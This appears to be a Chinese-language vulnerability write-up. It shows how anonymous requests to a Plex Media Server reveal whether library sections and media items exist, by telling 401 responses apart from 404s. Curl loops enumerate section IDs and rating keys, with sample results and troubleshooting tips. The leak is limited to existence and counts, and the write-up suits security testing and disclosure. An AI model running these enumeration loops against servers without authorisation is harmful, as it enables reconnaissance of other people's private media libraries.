# Plex Media Server 未认证存在性 oracle（401 vs 404）

## 前置
- Plex Media Server 可直连（本例 HTTP/TLS 同端口 22314）
- 无需任何 Plex token / Cookie / 账号

## 1) 确认服务身份（匿名）
GET /identity HTTP/1.1
Host: <HOST>:<PORT>

→ 200 OK
X-Plex-Protocol: 1.0
<MediaContainer ... machineIdentifier="..." version="1.43.5.11079-b3b13e506" claimed="1">

## 2) 媒体库枚举（section id）
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "section $i: %{http_code}\n" --noproxy '*' \
    "http://<HOST>:<PORT>/library/sections/$i"
done

判据：
- 401 Unauthorized（正文 <h1>401 Unauthorized</h1>）→ 该 section 存在（鉴权在查库之后）
- 404 Not Found（正文 <h1>404 Not Found</h1>）→ 该 section 不存在

本例 1/2/3 → 401，4/5 → 404；扩扫 50/100/1000 均 404，结论：3 个媒体库。

## 3) 媒体条目 rating key 枚举
for i in 1 2 3 9 10 100 500 1234 99999; do
  curl -s -o /dev/null -w "metadata $i: %{http_code}\n" --noproxy '*' \
    "http://<HOST>:<PORT>/library/metadata/$i"
done

本例 2、9、500 → 401（存在），其余 → 404。
存在项重复请求结果稳定（可作可靠性判据）。

## 4) 判据与边界
- 401/404 二分构成存在性 oracle；但 401 不返回对象内容，故只泄露“有/无”与数量
- 不要用 /library/sections/all 等聚合路径替代：需以单 ID 请求做二分
- 若所有路径都 401（含随机 ID），说明鉴权在查库之前，oracle 不成立
- 若所有路径都 404/200 HTML，可能是反代统一页，先取 /identity 验证真实 Plex

## 失败时的常见原因
- 目标端口被反代/防火墙统一改写成 403/HTML → 不是同一 oracle
- 用了 https 而端口只跑 http（或反之）→ TLS 报错，先确认 scheme
- 走记录代理得到代理错误页 → 加 --noproxy '*' 直连